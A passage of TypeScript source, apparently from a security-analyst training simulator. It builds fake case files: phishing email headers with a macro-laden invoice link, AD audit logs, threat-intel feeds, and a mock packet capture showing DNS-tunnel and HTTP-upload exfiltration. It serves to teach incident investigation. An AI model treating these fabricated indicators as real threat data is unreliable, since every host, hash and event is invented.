  eml: { id: 'eml', label: 'RFC 5322 Email Gateway & Auth-Results (.eml, simulated)', table: 'EmailEvents', aliases: ['eml'], schemaNote: 'Real Defender XDR table: EmailEvents (auth fields simplified).', rows: emlRows() },
  ad: { id: 'ad', label: 'Active Directory (4769/4662/4887/5136, simulated)', table: 'SecurityEvent', aliases: ['ad'], schemaNote: 'Real Sentinel table: SecurityEvent (DC security events).', rows: adRows() },
  misp: { id: 'misp', label: 'MISP Events, Warninglists & Decay (simulated)', table: 'MispIndicators_CL', aliases: ['misp'], schemaNote: 'No native Sentinel MISP table: custom log MispIndicators_CL.', rows: mispRows() },
  opencti: { id: 'opencti', label: 'OpenCTI STIX 2.1 Graph Relationships (simulated)', table: 'OpenCtiGraph_CL', aliases: ['opencti'], schemaNote: 'No native Sentinel OpenCTI table: custom log OpenCtiGraph_CL.', rows: openctiRows() },
  pipeline: { id: 'pipeline', label: 'Detection-as-Code CI & Tenant Connectors (simulated)', table: 'DetectionPipeline_CL', aliases: ['pipeline'], schemaNote: 'No native Sentinel pipeline table: custom log DetectionPipeline_CL.', rows: pipelineRows() },
}

export const ENTERPRISE_VM_FILES: VmFile[] = [
  {
    path: '/cases/security.evtx.jsonl',
    content: evtxRows().map((r) => JSON.stringify(r)).join('\n') + '\n',
  },
  {
    path: '/cases/memdump.vol.txt',
    content: memoryRows().map((r) => `${r.plugin} pid=${r.pid} ppid=${r.ppid} name=${r.name} prot=${r.protection} net=${r.netState} path=${r.path}`).join('\n') + '\n',
  },
  {
    path: '/cases/phish.eml',
    content: [
      'Return-Path: <ap@corp-invoices.example>',
      'Received: from mail-out.198-51-100.example (198.51.100.77) by mx1.corp.example; Sat, 02 Jan 2027 09:00:55 +0000',
      'From: Accounts Payable <ap@corp-invoices.example>',
      'To: a.rahman@corp.example',
      'Reply-To: settlements@quick-pay.example',
      'Subject: Overdue Invoice Q4 — Immediate Review',
      'Authentication-Results: mx1.corp.example; spf=pass (198.51.100.77); dkim=none; dmarc=fail header.from=corp-invoices.example',
      'Content-Type: multipart/mixed; boundary="btd-442"',
      'X-Attachment: invoice.docm sha256=9f2ca41b0000000000000000000000000000000000000000000000000000beef',
      'X-Body-URL: http://198.51.100.77/invoice.docm',
    ].join('\n') + '\n',
  },
  {
    path: '/cases/ad_audit.log',
    content: adRows().map((r) => `${r.time} EventID=${r.EventID} account=${r.account} enc=${r.encType} src=${r.srcIp} target=${r.target} right=${r.right} note="${r.note}"`).join('\n') + '\n',
  },
  {
    path: '/cases/misp_feed.json',
    content: JSON.stringify({ simulated: true, events: mispRows() }, null, 2) + '\n',
  },
  {
    path: '/cases/opencti_bundle.stix.json',
    content: JSON.stringify({ type: 'bundle', simulated: true, objects: openctiRows() }, null, 2) + '\n',
  },
  {
    path: '/cases/pipeline_ci.log',
    content: pipelineRows().map((r) => `component=${r.component} kind=${r.kind} status=${r.status} tp=${r.tpHits} fp=${r.fpHits} eps=${r.epsPerMin} lagMin=${r.lagMin} note="${r.note}"`).join('\n') + '\n',
  },
  {
    path: '/cases/capture.pcap.txt',
    content: [
      'frame=1 src=10.20.4.31 dst=10.20.1.53 proto=DNS len=68 qry=portal.corp.example type=A',
      'frame=2 src=10.20.4.31 dst=10.20.1.53 proto=DNS len=244 qry=5365637265744368756e6b31.tunnel.example.net type=TXT',
      'frame=3 src=10.20.4.31 dst=10.20.1.53 proto=DNS len=248 qry=5365637265744368756e6b32.tunnel.example.net type=TXT',
      'frame=4 src=10.20.4.31 dst=198.51.100.77 proto=HTTP len=1480 method=POST uri=/upload ua=curl/8.4.0',
      'frame=5 src=10.20.4.31 dst=198.51.100.77 proto=TLS len=512 sni=cdn-sync.example ja4=t13d1516h2_8daaf6152771_e5627efa2ab1',
      'frame=6 src=10.20.5.44 dst=142.250.185.78 proto=TLS len=120 sni=www.google.com ja4=t13d1517h2_8daaf6152771_b186095e22b6',
    ].join('\n') + '\n',
  },
]
